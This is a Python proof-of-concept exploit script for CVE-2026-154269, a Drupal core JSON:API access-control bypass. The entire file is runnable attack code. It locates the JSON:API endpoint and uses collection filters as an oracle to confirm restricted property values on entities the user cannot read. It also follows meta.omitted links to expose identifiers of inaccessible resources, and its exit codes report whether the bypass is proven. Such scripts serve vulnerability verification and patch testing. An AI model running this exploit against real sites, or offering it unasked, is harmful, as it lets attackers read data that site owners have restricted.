#!/usr/bin/env python3
"""CVE-2026-154269: Drupal core JSON:API access-control bypass proof.

Checks a collection-filter access bypass (--value) and meta.omitted
disclosure (--omitted). Python 3.9+, standard library only; read-only GETs.
"""
from __future__ import annotations

import argparse
import http.client
import json
import math
import ssl
import sys
from urllib.parse import parse_qsl, urlencode, urlsplit

ACCEPT = "application/vnd.api+json"
USER_AGENT = "CVE-2026-154269-poc/1.0"
API_PATHS = ("/jsonapi", "/api")


class TargetError(Exception):
    pass


def default_port(scheme: str) -> int:
    return 443 if scheme == "https" else 80


def jsonapi_document(content_type: str, body: bytes):
    if "application/vnd.api+json" not in (content_type or "").lower():
        return None
    try:
        document = json.loads(body.decode("utf-8"))
    except (UnicodeDecodeError, json.JSONDecodeError):
        return None
    if not isinstance(document, dict) or document.get("jsonapi") is None:
        return None
    return document


def is_jsonapi_error(content_type: str, body: bytes) -> bool:
    document = jsonapi_document(content_type, body)
    return (
        document is not None
        and isinstance(document.get("errors"), list)
        and len(document["errors"]) > 0
    )


class Client:
    def __init__(self, base_url: str, timeout: float, insecure: bool) -> None:
        parts = urlsplit(base_url)
        if parts.scheme not in ("http", "https") or not parts.hostname:
            raise ValueError("base URL must be http(s)://host[:port][/prefix]")
        self.base_url = base_url
        self.scheme = parts.scheme
        self.host = parts.hostname
        self.port = parts.port or default_port(parts.scheme)
        self.prefix = parts.path.rstrip("/")
        self.timeout = timeout
        self.insecure = insecure
        self.origin = (self.scheme, self.host.lower(), self.port)

    def request(self, path: str, query=None):
        full_path = self.prefix + path
        if query:
            encoded = urlencode(query, doseq=True)
            if encoded:
                full_path += "?" + encoded
        if self.scheme == "https":
            context = ssl._create_unverified_context() if self.insecure else ssl.create_default_context()
            conn = http.client.HTTPSConnection(self.host, self.port, timeout=self.timeout, context=context)
        else:
            conn = http.client.HTTPConnection(self.host, self.port, timeout=self.timeout)
        try:
            conn.request(
                "GET",
                full_path,
                headers={"Accept": ACCEPT, "User-Agent": USER_AGENT},
            )
            response = conn.getresponse()
            status = response.status
            content_type = response.getheader("Content-Type", "")
            body = response.read()
        finally:
            conn.close()
        return status, content_type, body

    def get_json(self, path: str, query=None):
        status, content_type, body = self.request(path, query)
        if status != 200:
            return status, None, content_type
        try:
            document = json.loads(body.decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError) as exc:
            raise TargetError(
                "HTTP 200 for %s but body is not JSON (Content-Type: %s): %s"
                % (path, content_type or "<missing>", exc)
            )
        if not isinstance(document, dict):
            raise TargetError("HTTP 200 for %s but JSON body is not an object" % path)
        return status, document, content_type


def normalize_api_path(path: str) -> str:
    path = path.strip()
    if not path or path.strip("/") == "" or "?" in path or "#" in path:
        raise ValueError("JSON:API path must be a path without query or fragment")
    return "/" + path.strip("/")


def detect_api_base(client: Client, explicit) -> str:
    candidates = [explicit] if explicit else list(API_PATHS)
    tried = []
    for api_base in candidates:
        status, content_type, body = client.request(api_base)
        tried.append("%s (HTTP %s)" % (api_base, status))
        if status == 200 and jsonapi_document(content_type, body) is not None:
            print("JSON:API base: %s" % api_base)
            return api_base
        if status == 500 and jsonapi_document(content_type, body) is not None:
            print("JSON:API base: %s (entrypoint HTTP 500)" % api_base)
            return api_base
    if explicit:
        raise TargetError("JSON:API entrypoint %s not found" % ", ".join(tried))
    raise TargetError("JSON:API entrypoint not found at %s" % ", ".join(tried))


def normalize_resource_path(resource: str) -> str:
    resource = resource.strip("/")
    if "/" not in resource and "--" in resource:
        resource = resource.replace("--", "/", 1)
    return resource


def entity_path(api_base: str, type_name: str, uuid: str) -> str:
    entity_type, _, bundle = type_name.partition("--")
    if not bundle:
        raise TargetError("unexpected resource type without bundle: %r" % type_name)
    return "%s/%s/%s/%s" % (api_base, entity_type, bundle, uuid)


def relationship_identifiers(resource_object: dict, relationship: str):
    relationships = resource_object.get("relationships")
    if not isinstance(relationships, dict):
        raise TargetError("resource object has no relationships object")
    relationship_object = relationships.get(relationship)
    if not isinstance(relationship_object, dict):
        raise TargetError("resource object has no %r relationship" % relationship)
    if "data" not in relationship_object:
        raise TargetError("%r relationship has no data member" % relationship)
    data = relationship_object.get("data")
    if isinstance(data, dict):
        data = [data]
    if not isinstance(data, list):
        raise TargetError("%r relationship data is not an object or list" % relationship)
    identifiers = []
    seen = set()
    for item in data:
        if not isinstance(item, dict):
            raise TargetError("%r relationship contains a non-object identifier" % relationship)
        type_name = item.get("type")
        uuid = item.get("id")
        if not isinstance(type_name, str) or not isinstance(uuid, str):
            raise TargetError("%r relationship identifier lacks string type/id" % relationship)
        key = (type_name, uuid)
        if key not in seen:
            seen.add(key)
            identifiers.append(key)
    return identifiers


def label_of(attributes: dict) -> str:
    if not isinstance(attributes, dict):
        return ""
    for key in ("title", "name"):
        value = attributes.get(key)
        if isinstance(value, str):
            return value
    return ""


def first_list_item_type_ids(document: dict):
    data = document.get("data")
    if not isinstance(data, list):
        raise TargetError("collection response has a non-list 'data' member")
    result = []
    for item in data:
        if not isinstance(item, dict):
            raise TargetError("collection response contains a non-object resource")
        type_name = item.get("type")
        uuid = item.get("id")
        if not isinstance(type_name, str) or not isinstance(uuid, str):
            raise TargetError("collection response resource lacks string type/id")
        result.append((type_name, uuid))
    return result


def check_filter(client: Client, api_base: str, resource: str, relationship: str, prop: str, values):
    filter_proven = False
    errors = []
    resource_path = "%s/%s" % (api_base, resource)
    for value in values:
        filter_key = "filter[%s.%s]" % (relationship, prop)
        query = [(filter_key, value), ("page[limit]", "50")]
        print("FILTER %s=%s" % (filter_key, value))
        status, document, content_type = client.get_json(resource_path, query)
        if status != 200:
            message = "  %s -> HTTP %s (Content-Type: %s); cannot assess" % (
                resource_path,
                status,
                content_type or "<missing>",
            )
            print(message)
            errors.append(message.strip())
            continue
        data = document.get("data")
        if not isinstance(data, list):
            raise TargetError("collection response has a non-list 'data' member")
        print("  %s -> HTTP 200, %d resource(s) returned" % (resource_path, len(data)))
        if not data:
            print("  no resource matched; no bypass proven for this value")
            continue
        for resource_object in data:
            if not isinstance(resource_object, dict):
                raise TargetError("collection response contains a non-object resource")
            attributes = resource_object.get("attributes", {})
            resource_type = resource_object.get("type")
            resource_uuid = resource_object.get("id")
            if not isinstance(resource_type, str) or not isinstance(resource_uuid, str):
                raise TargetError("matched resource lacks string type/id")
            label = label_of(attributes)
            print("  matched %s %s%s" % (resource_type, resource_uuid, (" (%s)" % label) if label else ""))
            try:
                identifiers = relationship_identifiers(resource_object, relationship)
            except TargetError as exc:
                message = "  cannot classify match: %s" % exc
                print(message)
                errors.append(message.strip())
                continue
            if not identifiers:
                message = "  %r relationship has no identifiers; cannot classify match" % relationship
                print(message)
                errors.append(message.strip())
                continue
            inaccessible = []
            classification_failed = False
            for type_name, uuid in identifiers:
                path = entity_path(api_base, type_name, uuid)
                ref_status, ref_content_type, ref_body = client.request(path)
                if ref_status == 200:
                    referenced = jsonapi_document(ref_content_type, ref_body)
                    if referenced is None:
                        message = (
                            "  referenced %s %s -> HTTP 200 but not a JSON:API resource document "
                            "(Content-Type: %s); unclassified"
                            % (type_name, uuid, ref_content_type or "<missing>")
                        )
                        print(message)
                        errors.append(message.strip())
                        classification_failed = True
                        continue
                    ref_data = referenced.get("data")
                    if (
                        not isinstance(ref_data, dict)
                        or ref_data.get("type") != type_name
                        or ref_data.get("id") != uuid
                    ):
                        message = (
                            "  referenced %s %s -> HTTP 200 but JSON:API data has unexpected "
                            "type/id; unclassified" % (type_name, uuid)
                        )
                        print(message)
                        errors.append(message.strip())
                        classification_failed = True
                        continue
                    ref_attributes = ref_data.get("attributes")
                    if ref_attributes is None:
                        ref_attributes = {}
                    if not isinstance(ref_attributes, dict):
                        message = (
                            "  referenced %s %s -> HTTP 200 but attributes is not an object; "
                            "unclassified" % (type_name, uuid)
                        )
                        print(message)
                        errors.append(message.strip())
                        classification_failed = True
                        continue
                    print(
                        "    referenced %s %s -> HTTP 200, %s=%r"
                        % (type_name, uuid, prop, ref_attributes.get(prop))
                    )
                elif ref_status in (401, 403):
                    if is_jsonapi_error(ref_content_type, ref_body):
                        print(
                            "    referenced %s %s -> HTTP %s JSON:API access denied (inaccessible)"
                            % (type_name, uuid, ref_status)
                        )
                        inaccessible.append((type_name, uuid, ref_status))
                    else:
                        message = (
                            "  referenced %s %s -> HTTP %s but not a JSON:API error response; "
                            "not classified as an entity access denial"
                            % (type_name, uuid, ref_status)
                        )
                        print(message)
                        errors.append(message.strip())
                        classification_failed = True
                else:
                    message = "  referenced %s %s -> HTTP %s (Content-Type: %s); unclassified" % (
                        type_name,
                        uuid,
                        ref_status,
                        ref_content_type or "<missing>",
                    )
                    print(message)
                    errors.append(message.strip())
                    classification_failed = True
            if classification_failed:
                print("  inconclusive referenced-entity classification; not used for proof")
                continue
            for type_name, uuid, ref_status in inaccessible:
                confirm_query = [
                    (filter_key, value),
                    ("filter[%s.id]" % relationship, uuid),
                    ("page[limit]", "50"),
                ]
                confirm_status, confirm_document, confirm_content_type = client.get_json(
                    resource_path, confirm_query
                )
                if confirm_status != 200:
                    message = (
                        "  confirmation filter %s.id=%s -> HTTP %s (Content-Type: %s); inconclusive"
                        % (relationship, uuid, confirm_status, confirm_content_type or "<missing>")
                    )
                    print(message)
                    errors.append(message.strip())
                    continue
                try:
                    matched_ids = first_list_item_type_ids(confirm_document)
                except TargetError as exc:
                    message = "  confirmation filter %s.id=%s: %s" % (relationship, uuid, exc)
                    print(message)
                    errors.append(message.strip())
                    continue
                print(
                    "  confirmation filter %s=%s AND %s.id=%s -> HTTP 200, %d resource(s) returned"
                    % (filter_key, value, relationship, uuid, len(matched_ids))
                )
                if (resource_type, resource_uuid) in matched_ids:
                    print(
                        "  BYPASS PROVEN: filter matched %s=%s on inaccessible %s %s "
                        "(direct GET HTTP %s)" % (prop, value, type_name, uuid, ref_status)
                    )
                    filter_proven = True
                else:
                    print(
                        "  confirmation did not attribute the match to inaccessible %s %s"
                        % (type_name, uuid)
                    )
    return filter_proven, errors


def check_omitted(client: Client, api_base: str, resource: str):
    omitted_proven = False
    errors = []
    resource_path = "%s/%s" % (api_base, resource)
    print("OMITTED %s" % resource_path)
    status, document, content_type = client.get_json(resource_path, {"page[limit]": "50"})
    if status != 200:
        message = "  %s -> HTTP %s (Content-Type: %s); cannot assess" % (
            resource_path,
            status,
            content_type or "<missing>",
        )
        print(message)
        errors.append(message.strip())
        return omitted_proven, errors
    data = document.get("data")
    if not isinstance(data, list):
        raise TargetError("collection response has a non-list 'data' member")
    print("  %s -> HTTP 200, %d resource(s) returned" % (resource_path, len(data)))
    meta = document.get("meta")
    if meta is None:
        print("  no meta member")
        return omitted_proven, errors
    if not isinstance(meta, dict):
        raise TargetError("collection response 'meta' is not an object")
    omitted = meta.get("omitted")
    if omitted is None:
        print("  no meta.omitted member")
        return omitted_proven, errors
    if not isinstance(omitted, dict):
        raise TargetError("meta.omitted is not an object")
    links = omitted.get("links")
    if links is None:
        print("  meta.omitted has no links")
        return omitted_proven, errors
    if not isinstance(links, dict):
        raise TargetError("meta.omitted.links is not an object")
    omitted_links = []
    for key, value in links.items():
        if key == "help":
            continue
        if not isinstance(value, dict) or not isinstance(value.get("href"), str):
            message = "  meta.omitted[%s] has no string href; malformed" % key
            print(message)
            errors.append(message.strip())
            continue
        omitted_links.append((key, value["href"]))
    if not omitted_links:
        print("  meta.omitted has only the help link")
        return omitted_proven, errors
    required_prefix = (client.prefix + api_base + "/") if client.prefix else (api_base + "/")
    for key, href in omitted_links:
        try:
            parts = urlsplit(href)
            if parts.scheme or parts.netloc:
                href_scheme = parts.scheme or client.scheme
                href_host = (parts.hostname or "").lower()
                href_port = parts.port or default_port(href_scheme)
                if (href_scheme, href_host, href_port) != client.origin:
                    message = "  meta.omitted[%s] href is not same-origin: %s" % (key, href)
                    print(message)
                    errors.append(message.strip())
                    continue
            path = parts.path
            query = parse_qsl(parts.query, keep_blank_values=True)
        except ValueError as exc:
            message = "  meta.omitted[%s] href is malformed: %s" % (key, exc)
            print(message)
            errors.append(message.strip())
            continue
        if not path.startswith(required_prefix):
            message = "  meta.omitted[%s] href is not a JSON:API resource path: %s" % (key, href)
            print(message)
            errors.append(message.strip())
            continue
        if client.prefix:
            path = path[len(client.prefix):]
        link_status, link_content_type, link_body = client.request(path, query)
        print("  meta.omitted[%s] -> %s -> HTTP %s" % (key, href, link_status))
        if link_status in (401, 403) and is_jsonapi_error(link_content_type, link_body):
            print(
                "  DISCLOSURE PROVEN: collection disclosed a resource identifier that JSON:API "
                "access control denies (HTTP %s)" % link_status
            )
            omitted_proven = True
        elif link_status == 200:
            if jsonapi_document(link_content_type, link_body) is None:
                message = (
                    "  meta.omitted[%s] link returned HTTP 200 but not a JSON:API resource document "
                    "(Content-Type: %s); inconclusive"
                    % (key, link_content_type or "<missing>")
                )
                print(message)
                errors.append(message.strip())
            else:
                print("  disclosed link is readable by this user")
        else:
            message = (
                "  meta.omitted[%s] link returned HTTP %s (Content-Type: %s); inconclusive"
                % (key, link_status, link_content_type or "<missing>")
            )
            print(message)
            errors.append(message.strip())
    return omitted_proven, errors


def positive_timeout(text: str) -> float:
    try:
        value = float(text)
    except ValueError:
        raise argparse.ArgumentTypeError("must be a number")
    if not math.isfinite(value) or value <= 0:
        raise argparse.ArgumentTypeError("must be a finite number greater than 0")
    return value


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(
        description=(
            "Proof for CVE-2026-154269 (Drupal core JSON:API insufficient access checks). "
            "Exit 0: bypass/disclosure observed; 1: checks completed, not demonstrated; 2: error."
        )
    )
    parser.add_argument("base_url", help="Drupal site root URL, e.g. http://drupal.example:8080")
    parser.add_argument(
        "--jsonapi-path",
        default=None,
        help="JSON:API base path (default: auto-detect /jsonapi and /api)",
    )
    parser.add_argument(
        "--resource",
        default="node/article",
        help="JSON:API collection resource path or type (default: node/article)",
    )
    parser.add_argument(
        "--relationship",
        default="field_tags",
        help="multi-value entity reference field used by the filter oracle (default: field_tags)",
    )
    parser.add_argument(
        "--property",
        default="name",
        help="property of the referenced entity to filter on (default: name)",
    )
    parser.add_argument(
        "--value",
        action="append",
        default=[],
        metavar="VALUE",
        help="candidate restricted value for the filter oracle (repeatable)",
    )
    parser.add_argument(
        "--omitted",
        action="store_true",
        help="check collection responses for meta.omitted links to inaccessible resources",
    )
    parser.add_argument(
        "--timeout",
        type=positive_timeout,
        default=10.0,
        help="network timeout in seconds, > 0 (default: 10)",
    )
    parser.add_argument("--insecure", action="store_true", help="do not verify TLS certificates")
    args = parser.parse_args(argv)
    if not args.value and not args.omitted:
        parser.error("provide at least one --value or --omitted")
    explicit_api_path = None
    if args.jsonapi_path is not None:
        try:
            explicit_api_path = normalize_api_path(args.jsonapi_path)
        except ValueError as exc:
            parser.error(str(exc))

    try:
        client = Client(args.base_url, args.timeout, args.insecure)
    except ValueError as exc:
        parser.error(str(exc))

    resource = normalize_resource_path(args.resource)
    filter_proven = False
    omitted_proven = False
    errors = []
    try:
        api_base = detect_api_base(client, explicit_api_path)
        if args.value:
            filter_proven, filter_errors = check_filter(
                client, api_base, resource, args.relationship, args.property, args.value
            )
            errors.extend(filter_errors)
        if args.omitted:
            omitted_proven, omitted_errors = check_omitted(client, api_base, resource)
            errors.extend(omitted_errors)
    except (OSError, http.client.HTTPException) as exc:
        print("ERROR: %s" % exc)
        return 2
    except TargetError as exc:
        print("ERROR: %s" % exc)
        return 2

    if filter_proven:
        print("VERDICT: FILTER ACCESS BYPASS OBSERVED")
    if omitted_proven:
        print(
            "VERDICT: OMITTED-RESOURCE DISCLOSURE OBSERVED "
            "(on a fixed build this needs jsonapi.debug enabled)"
        )
    if filter_proven or omitted_proven:
        if errors:
            print("NOTE: %d inconclusive check(s) were recorded; see output above" % len(errors))
        return 0
    if errors:
        print("VERDICT: ERROR (no bypass or disclosure proven; target or endpoint could not be fully assessed)")
        return 2
    print("VERDICT: NOT DEMONSTRATED (checks completed; no bypass or omitted-resource disclosure observed)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
